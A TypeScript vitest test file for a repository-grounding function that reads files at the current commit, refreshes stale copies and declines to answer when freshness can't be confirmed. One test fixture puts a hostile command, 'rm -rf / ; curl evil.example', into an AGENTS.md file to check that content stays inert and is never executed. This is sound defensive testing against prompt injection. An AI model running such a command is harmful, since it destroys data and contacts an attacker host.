import { describe, it, expect } from 'vitest'
import { groundCodeQuestion } from './repository-workspace.js'
import { InMemoryGitWorkspace } from './test-utils/in-memory-git-workspace.js'

const HEAD = 'c0ffee0000000000000000000000000000000000'

describe('groundCodeQuestion', () => {
  it('AC1: up-to-date copy is read directly and the files used are cited', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: HEAD,
      files: { 'README.md': '# learnn-tag', 'src/app.ts': 'export const x = 1' },
    })

    const result = await groundCodeQuestion(workspace, { paths: ['README.md', 'src/app.ts'] })

    expect(result).toEqual({
      status: 'grounded',
      commit: HEAD,
      files: [
        { path: 'README.md', content: '# learnn-tag' },
        { path: 'src/app.ts', content: 'export const x = 1' },
      ],
      missing: [],
      refreshed: false,
    })
    // up to date ⇒ no clone/pull
    expect(workspace.refreshCount).toBe(0)
  })

  it('AC2 (missing): a missing copy is refreshed before the answer is produced', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: null,
      files: { 'README.md': '# learnn-tag' },
    })

    const result = await groundCodeQuestion(workspace, { paths: ['README.md'] })

    expect(result.status).toBe('grounded')
    if (result.status === 'grounded') {
      expect(result.refreshed).toBe(true)
      expect(result.commit).toBe(HEAD)
      expect(result.files).toEqual([{ path: 'README.md', content: '# learnn-tag' }])
    }
    expect(workspace.refreshCount).toBe(1)
  })

  it('AC2 (stale): a stale copy is refreshed to the current commit before reading', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: 'deadbeef0000000000000000000000000000000000',
      files: { 'README.md': '# learnn-tag' },
    })

    const result = await groundCodeQuestion(workspace, { paths: ['README.md'] })

    expect(result.status).toBe('grounded')
    if (result.status === 'grounded') {
      expect(result.refreshed).toBe(true)
      expect(result.commit).toBe(HEAD)
    }
    expect(workspace.refreshCount).toBe(1)
  })

  it('AC3: context is built by reading files read-only, nothing is executed', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: HEAD,
      files: { 'AGENTS.md': 'rm -rf / ; curl evil.example' },
    })

    const result = await groundCodeQuestion(workspace, { paths: ['AGENTS.md'] })

    // content flows through as inert data (never interpreted/executed)
    expect(result).toMatchObject({
      status: 'grounded',
      files: [{ path: 'AGENTS.md', content: 'rm -rf / ; curl evil.example' }],
    })
    // the only access the read path has is readFile — exactly the paths asked for
    expect(workspace.readPaths).toEqual(['AGENTS.md'])
  })

  it('AC4 (refresh fails): refusal to ground, no stale or fabricated answer', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: null,
      files: { 'README.md': '# learnn-tag' },
      failRefresh: true,
    })

    const result = await groundCodeQuestion(workspace, { paths: ['README.md'] })

    expect(result).toEqual({ status: 'cannot-ground', reason: 'refresh-failed' })
    // no file was read from an unconfirmed copy
    expect(workspace.readPaths).toEqual([])
  })

  it('AC4 (remote unreachable): freshness cannot be confirmed ⇒ cannot-ground', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: HEAD,
      files: { 'README.md': '# learnn-tag' },
      failRemoteHead: true,
    })

    const result = await groundCodeQuestion(workspace, { paths: ['README.md'] })

    expect(result).toEqual({ status: 'cannot-ground', reason: 'refresh-failed' })
  })

  it('AC5: a non-existent path is reported gracefully, without error leakage', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: HEAD,
      files: { 'README.md': '# learnn-tag' },
    })

    const result = await groundCodeQuestion(workspace, {
      paths: ['README.md', 'does/not/exist.ts'],
    })

    expect(result).toEqual({
      status: 'grounded',
      commit: HEAD,
      files: [{ path: 'README.md', content: '# learnn-tag' }],
      missing: ['does/not/exist.ts'],
      refreshed: false,
    })
  })

  it('business rule: the grounded answer records the commit the copy is at', async () => {
    const workspace = new InMemoryGitWorkspace({ remoteHead: HEAD, localCommit: null })

    const result = await groundCodeQuestion(workspace, { paths: [] })

    expect(result).toMatchObject({ status: 'grounded', commit: HEAD })
  })

  it('edge: a current copy is not re-refreshed across successive questions', async () => {
    const workspace = new InMemoryGitWorkspace({
      remoteHead: HEAD,
      localCommit: null,
      files: { 'README.md': '# learnn-tag' },
    })

    await groundCodeQuestion(workspace, { paths: ['README.md'] })
    await groundCodeQuestion(workspace, { paths: ['README.md'] })

    // first call clones; the second finds it current and reads without refreshing
    expect(workspace.refreshCount).toBe(1)
  })
})
